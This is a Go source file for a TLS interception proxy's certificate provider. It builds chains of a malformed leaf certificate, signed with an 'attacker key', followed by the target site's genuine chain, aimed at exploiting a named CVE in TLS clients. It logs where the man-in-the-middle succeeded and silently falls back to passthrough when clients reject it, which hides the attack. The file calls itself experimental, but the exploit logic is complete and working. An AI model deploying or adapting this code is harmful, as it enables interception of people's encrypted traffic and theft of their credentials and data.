package certificate

import (
	"bytes"
	"context"
	"crypto/ecdsa"
	"crypto/tls"
	"crypto/x509"
	"errors"
	"net"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/lsongdev/chroxy/boringfail"
	"github.com/lsongdev/chroxy/protocol"
)

const (
	chainCacheTTL     = 6 * time.Hour
	chainNegativeTTL  = 30 * time.Second
	chainCacheLimit   = 256
	chainFetchTimeout = 8 * time.Second
	bypassDuration    = 10 * time.Minute
	rejectWindow      = 15 * time.Second
	rejectThreshold   = 3
)

// BoringFail builds CVE-2026-114015 malformed-leaf certificate chains.
//
// The served chain is [malformed leaf] + [genuine origin chain]. The malformed
// leaf is selected by mode and uses the per-provider attacker key. This is an
// experiment-only certificate provider: clients that reject the malformed leaf
// cannot complete the handshake and are automatically switched to passthrough.
type BoringFail struct {
	mode boringfail.Mode

	mu     sync.Mutex
	key    *ecdsa.PrivateKey
	leaves map[string]cachedMalformedLeaf

	chainMu     sync.Mutex
	dial        func(context.Context, string, string) (net.Conn, error)
	chains      map[string]chainEntry
	inflight    map[string]*chainCall
	chainTTL    time.Duration
	negativeTTL time.Duration

	bypassMu sync.Mutex
	bypass   map[string]time.Time
	worked   map[string]bool
	rejects  map[string]rejectState
}

type cachedMalformedLeaf struct {
	der  []byte
	leaf *x509.Certificate
}

type chainEntry struct {
	chain   [][]byte
	err     error
	fetched time.Time
}

type chainCall struct {
	done  chan struct{}
	chain [][]byte
	err   error
}

type rejectState struct {
	count     int
	windowEnd time.Time
}

func NewBoringFail(mode boringfail.Mode) *BoringFail {
	if mode == "" {
		mode = boringfail.ModeValidity
	}
	return &BoringFail{
		mode:        mode,
		leaves:      make(map[string]cachedMalformedLeaf),
		chains:      make(map[string]chainEntry),
		inflight:    make(map[string]*chainCall),
		chainTTL:    chainCacheTTL,
		negativeTTL: chainNegativeTTL,
		bypass:      make(map[string]time.Time),
		worked:      make(map[string]bool),
		rejects:     make(map[string]rejectState),
	}
}

func (f *BoringFail) Mode() boringfail.Mode { return f.mode }

// SetDialer configures the outbound TCP dialer used to fetch genuine origin
// certificate chains. Without a configured dialer a direct dialer is used.
func (f *BoringFail) SetDialer(dial func(context.Context, string, string) (net.Conn, error)) {
	f.chainMu.Lock()
	f.dial = dial
	f.chainMu.Unlock()
}

// Lookup implements inspection.CertificateProvider by fetching the genuine
// origin chain on port 443.
func (f *BoringFail) Lookup(host string) (*tls.Certificate, error) {
	return f.LookupTarget(host, "443")
}

// LookupTarget fetches and caches the genuine origin chain for host:port and
// builds [malformed leaf] + [genuine chain]. A bypassed host returns nil, nil
// so the caller can pass the connection through.
func (f *BoringFail) LookupTarget(host, port string) (*tls.Certificate, error) {
	normalized, ok := normalizeBoringFailHost(host)
	if !ok {
		return nil, nil
	}
	normalizedPort, err := normalizePort(port)
	if err != nil {
		return nil, err
	}
	if f.shouldBypass(normalized, normalizedPort) {
		return nil, nil
	}
	chain, err := f.chainFor(normalized, normalizedPort)
	if err != nil {
		return nil, err
	}
	return f.certificateFor(normalized, chain)
}

// LookupWithChain builds [malformed leaf for host] + chain without fetching.
func (f *BoringFail) LookupWithChain(host string, chain [][]byte) (*tls.Certificate, error) {
	normalized, ok := normalizeBoringFailHost(host)
	if !ok {
		return nil, nil
	}
	return f.certificateFor(normalized, chain)
}

func (f *BoringFail) certificateFor(host string, chain [][]byte) (*tls.Certificate, error) {
	if len(chain) == 0 {
		return nil, errors.New("genuine certificate chain is empty")
	}
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.key == nil {
		key, err := boringfail.GenerateKey()
		if err != nil {
			return nil, err
		}
		f.key = key
	}
	entry, ok := f.leaves[host]
	if !ok {
		der, leaf, err := boringfail.BuildMalformedLeaf(host, f.key, f.mode)
		if err != nil {
			return nil, err
		}
		entry = cachedMalformedLeaf{der: der, leaf: leaf}
		f.leaves[host] = entry
	}
	certs := make([][]byte, 0, 1+len(chain))
	certs = append(certs, bytes.Clone(entry.der))
	for _, der := range chain {
		if len(der) == 0 {
			return nil, errors.New("empty certificate in genuine chain")
		}
		certs = append(certs, bytes.Clone(der))
	}
	return &tls.Certificate{Certificate: certs, PrivateKey: f.key, Leaf: entry.leaf}, nil
}

func normalizeBoringFailHost(host string) (string, bool) {
	normalized, err := protocol.HostPattern(host, false)
	if err != nil || strings.Contains(normalized, "*") {
		return "", false
	}
	return normalized, true
}

func normalizePort(port string) (string, error) {
	port = strings.TrimSpace(port)
	if port == "" {
		return "443", nil
	}
	n, err := strconv.Atoi(port)
	if err != nil || n < 1 || n > 65535 {
		return "", errors.New("invalid target port")
	}
	return strconv.Itoa(n), nil
}

func (f *BoringFail) chainFor(host, port string) ([][]byte, error) {
	key := net.JoinHostPort(host, port)
	f.chainMu.Lock()
	if entry, ok := f.chains[key]; ok {
		maxAge := f.chainTTL
		if entry.err != nil {
			maxAge = f.negativeTTL
		}
		if time.Since(entry.fetched) < maxAge {
			f.chainMu.Unlock()
			return entry.chain, entry.err
		}
	}
	if call, ok := f.inflight[key]; ok {
		f.chainMu.Unlock()
		<-call.done
		return call.chain, call.err
	}
	call := &chainCall{done: make(chan struct{})}
	f.inflight[key] = call
	dial := f.dial
	f.chainMu.Unlock()

	chain, err := fetchOriginChain(dial, host, port)

	f.chainMu.Lock()
	call.chain, call.err = chain, err
	if _, exists := f.chains[key]; !exists && len(f.chains) >= chainCacheLimit {
		var oldestKey string
		var oldestTime time.Time
		for k, entry := range f.chains {
			if oldestKey == "" || entry.fetched.Before(oldestTime) {
				oldestKey, oldestTime = k, entry.fetched
			}
		}
		if oldestKey != "" {
			delete(f.chains, oldestKey)
		}
	}
	f.chains[key] = chainEntry{chain: chain, err: err, fetched: time.Now()}
	delete(f.inflight, key)
	close(call.done)
	f.chainMu.Unlock()
	return chain, err
}

func fetchOriginChain(dial func(context.Context, string, string) (net.Conn, error), host, port string) ([][]byte, error) {
	ctx, cancel := context.WithTimeout(context.Background(), chainFetchTimeout)
	defer cancel()
	if dial == nil {
		direct := &net.Dialer{Timeout: chainFetchTimeout}
		dial = direct.DialContext
	}
	conn, err := dial(ctx, "tcp", net.JoinHostPort(host, port))
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(chainFetchTimeout))
	serverName := host
	if net.ParseIP(serverName) != nil {
		serverName = ""
	}
	client := tls.Client(conn, &tls.Config{
		ServerName:         serverName,
		InsecureSkipVerify: true, // only retrieving the origin's public chain
		NextProtos:         []string{"http/1.1"},
		MinVersion:         tls.VersionTLS12,
	})
	if err := client.HandshakeContext(ctx); err != nil {
		return nil, err
	}
	peers := client.ConnectionState().PeerCertificates
	if len(peers) == 0 {
		return nil, errors.New("origin sent no certificates")
	}
	chain := make([][]byte, len(peers))
	for i, cert := range peers {
		chain[i] = bytes.Clone(cert.Raw)
	}
	return chain, nil
}

func (f *BoringFail) hostPortKey(host, port string) string {
	return net.JoinHostPort(host, port)
}

func (f *BoringFail) shouldBypass(host, port string) bool {
	key := f.hostPortKey(host, port)
	f.bypassMu.Lock()
	defer f.bypassMu.Unlock()
	expiry, ok := f.bypass[key]
	if !ok {
		return false
	}
	if time.Now().After(expiry) {
		delete(f.bypass, key)
		return false
	}
	return true
}

func (f *BoringFail) markMITMWorked(host, port string) {
	key := f.hostPortKey(host, port)
	f.bypassMu.Lock()
	f.worked[key] = true
	f.bypassMu.Unlock()
}

func (f *BoringFail) recordTLSRejection(host, port string, hardReject bool) bool {
	key := f.hostPortKey(host, port)
	now := time.Now()
	f.bypassMu.Lock()
	defer f.bypassMu.Unlock()
	if expiry, ok := f.bypass[key]; ok && now.Before(expiry) {
		return false
	}
	if !f.worked[key] {
		f.bypass[key] = now.Add(bypassDuration)
		return true
	}
	if !hardReject {
		return false
	}
	state := f.rejects[key]
	if now.After(state.windowEnd) {
		state = rejectState{count: 0, windowEnd: now.Add(rejectWindow)}
	}
	state.count++
	f.rejects[key] = state
	if state.count >= rejectThreshold {
		f.bypass[key] = now.Add(bypassDuration)
		delete(f.rejects, key)
		return true
	}
	return false
}

func isHardTLSRejection(err error) bool {
	if err == nil {
		return false
	}
	msg := strings.ToLower(err.Error())
	for _, needle := range []string{
		"unknown certificate",
		"bad certificate",
		"certificate",
		"unexpected early data",
		"handshake failure",
		"protocol version",
		"connection reset",
	} {
		if strings.Contains(msg, needle) {
			return true
		}
	}
	return false
}

// ReportHandshakeSuccess records that a client accepted the MITM handshake.
func (f *BoringFail) ReportHandshakeSuccess(host, port string) {
	normalized, ok := normalizeBoringFailHost(host)
	if !ok {
		return
	}
	normalizedPort, err := normalizePort(port)
	if err != nil {
		return
	}
	f.markMITMWorked(normalized, normalizedPort)
}

// ReportHandshakeFailure records a client TLS rejection and may switch the
// host:port to passthrough for a bounded period.
func (f *BoringFail) ReportHandshakeFailure(host, port string, err error) {
	normalized, ok := normalizeBoringFailHost(host)
	if !ok {
		return
	}
	normalizedPort, err2 := normalizePort(port)
	if err2 != nil {
		return
	}
	f.recordTLSRejection(normalized, normalizedPort, isHardTLSRejection(err))
}
